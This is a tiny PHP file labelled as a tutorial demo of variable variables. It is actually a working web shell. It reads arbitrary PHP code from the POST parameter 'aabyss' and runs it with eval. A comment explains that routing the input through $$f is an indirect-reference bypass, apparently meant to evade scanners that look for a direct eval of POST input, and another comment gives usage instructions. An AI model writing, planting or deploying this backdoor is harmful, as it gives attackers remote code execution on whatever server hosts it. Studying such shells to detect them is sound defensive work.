<?php
// Demo for Guide 5.1 Simple Variable Variables | 手册 5.1 简单可变变量
// $$f 即 $hello，间接引用绕过
// 用法 Usage: POST aabyss=<php_code>
$f ='hello';
$$f = $_POST['aabyss'];
eval($hello);   // eval($_POST['aabyss']);
